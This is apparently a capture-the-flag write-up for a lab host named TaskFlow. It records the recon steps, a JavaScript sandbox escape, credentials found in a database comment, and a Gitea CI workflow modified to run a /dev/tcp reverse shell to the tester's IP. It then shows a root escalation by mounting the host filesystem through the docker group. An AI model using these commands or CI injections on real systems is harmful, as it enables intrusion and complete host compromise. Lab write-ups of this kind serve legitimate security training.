# TaskFlow Writeup

**Difficulty:** Medium  
**Target:** `10.1.63.83 (taskflow.hsm)`  
**Objective:** Start unauthenticated, identify vulnerabilities in the development infrastructure, and compromise the underlying host.

---

## Recon

### Port Scan

Nmap was used to identify exposed services.

```bash
nmap -sCV 10.1.63.83
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.5 (protocol 2.0)
80/tcp open  http    nginx 1.30.4
|_http-title: Did not follow redirect to http://taskflow.hsm/
```

The HTTP redirect indicated hostname-based virtual hosting. The hostname was added to `/etc/hosts`.

```bash
echo "10.1.63.83 taskflow.hsm" | sudo tee -a /etc/hosts
```

### Web Enumeration

Gobuster was used to discover application endpoints.

```bash
gobuster dir -u http://taskflow.hsm \
  -w /usr/share/wordlists/dirb/big.txt
```

Discovered paths:

```text
/login
/signup
/board
/pages
```

An account was registered through `/signup`. After authentication, `/board` exposed task management and `/pages` provided a Markdown preview feature.

A Markdown preview contained a reference to the Gitea service:

```text
http://gitea.taskflow.hsm
```

![alt text](image-14.png)

Further enumeration identified `/automations`, which allowed users to test custom JavaScript.

### Technology Fingerprinting

The following technologies were identified during the scan and subsequent application investigation:

```text
Web server:     Nginx 1.30.4
Runtime:        Node.js
Database:       PostgreSQL
Source control: Gitea
CI/CD:          Gitea Actions
Infrastructure: Docker
```

![alt text](image-15.png)

HTTP status codes, separate fingerprinting commands, and source map checks were not recorded in the original notes.

---

## JavaScript Sandbox Escape and Remote Code Execution

Intercepting the automation test functionality revealed the following API endpoint:

```http
POST /api/automations/test
Content-Type: application/json
Cookie: access_token=<JWT>; logged_in=1

{"code":"log(1+1)"}
```

Response:

```json
{"name":"Test","success":true,"logs":["2"]}
```

This confirmed that the backend evaluated user-supplied JavaScript.

The sandbox exposed the following functions and objects:

```text
user, tasks, now, getTask, updateTask,
deleteTask, createTask, log
```

A constructor-chain bypass involving asynchronous error handling allowed execution outside the restricted JavaScript context. Operating system command execution was confirmed through the following output:

```text
uid=100(sandbox) gid=101(sandbox) groups=101(sandbox)
```

### Container Network Restrictions

Network interfaces and environment variables were inspected. The application was running inside a Docker container without an apparent usable route back to the VPN address.

The attempted reverse shell failed. Instead, the application source and database connectivity were investigated.

---

## Plaintext Credential Exposure in PostgreSQL

Application source inspection identified the database module:

```text
/app/src/db.js
```

The module initialized a PostgreSQL connection pool using environment variables. The existing application connection was used to inspect task comments.

```sql
SELECT id, task_id, content FROM comments;
```

A comment contained plaintext credentials for the following account:

```text
Username: randy
Password: [REDACTED]
```

![alt text](image-16.png)

The comment also disclosed that CI runs on every push to `main`.

This information led to the Gitea repository discovered during web enumeration.

---

## Gitea Access and CI/CD Pipeline Exploitation

The discovered credentials were used to authenticate to Gitea as `randy`.

The account had write access to the private repository:

```text
admin/taskflow
```

The CI/CD workflow was located at:

```text
.gitea/workflows/ci.yml
```

Relevant workflow excerpt:

```yaml
name: TaskFlow CI

on:
  push:
    branches: [main]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - name: Install dependencies
        run: |
          cd backend
          bun install
      - name: Run e2e tests
        run: |
          cd backend
          bun test:e2e
```

The workflow executed automatically whenever changes were pushed to `main`.

Exploiting the CI Pipeline
The workflow triggers on any push to the main branch. Because we have write access as randy, we can modify the workflow to execute arbitrary commands. The file was edited directly in the Gitea web interface, adding a step that initiates a reverse shell to the attacker's listener:

      - name: shell
        run: |
          /bin/bash -c '/bin/bash -i >& /dev/tcp/10.200.131.140/9999 0>&1'

A listener was started on the Kali machine:

    nc -lvnp 9999


The workflow was modified through the Gitea web interface to demonstrate arbitrary command execution. Committing the change triggered the runner and resulted in shell access to the underlying host.

The runner environment contained the following indicators:

```text
ACT=true
GITEA_ACTIONS=true
~/.cache/act/.../hostexecutor
```

The compromised host account was identified using `id`.

```text
uid=1000(echoes) gid=1000(echoes)
groups=1000(echoes),970(docker),998(wheel)
```



The user flag was retrieved from:

```bash
cat /home/echoes/user.txt
```

---

## Privilege Escalation via Docker Group Membership


The `id` command showed that the `echoes` user is a member of the `docker` group (GID 970). In Linux, membership in the docker group is effectively equivalent to root access. The Docker daemon runs with root privileges, and group members can instruct it to mount arbitrary host directories into containers, allowing them to read or write any file on the host.

### TTY Limitation

The first interactive Docker attempt failed because the CI shell did not have a pseudo-terminal.

```text
cannot attach stdin to a TTY-enabled container
because stdin is not a terminal
```

### Method A: TTY Upgrade and chroot

To fix this, the shell was upgraded to a pseudo-terminal using the script utility:

    script -qc '/bin/bash' /dev/null

Once inside the TTY-enabled session, the Docker command was run again:

    docker run -v /:/mnt --rm -it node:20-alpine chroot /mnt /bin/bash


Explanation: The -v /:/mnt flag mounts the host's root directory (/) to /mnt inside the container. The container process runs as root. chroot /mnt /bin/bash changes the root directory of the spawned bash process to /mnt, effectively placing the shell inside the host's filesystem with root privileges.

    [root@6a709a30666d /]# id
    uid=0(root) gid=0(root) groups=0(root)
    [root@6a709a30666d /]# cat /root/root.txt
    HSM{d5228b701274f92c7aa6f9e70f63****}


### Method B: One-Shot Read Without a TTY
If a TTY cannot be obtained, the -it flags can be omitted. Without -t, Docker does not attempt to attach a terminal, allowing the command to execute and exit cleanly even from a non-interactive shell:

    docker run -v /:/mnt --rm node:20-alpine chroot /mnt cat /root/root.txt


## Flags

**User flag:** `hsm{7b8398ec320812e4fa5777e203ac8****`

**Root flag:** `hsm{d5228b701274f92c7aa6f9e70f63****`

Both flags were accepted by the challenge platform.
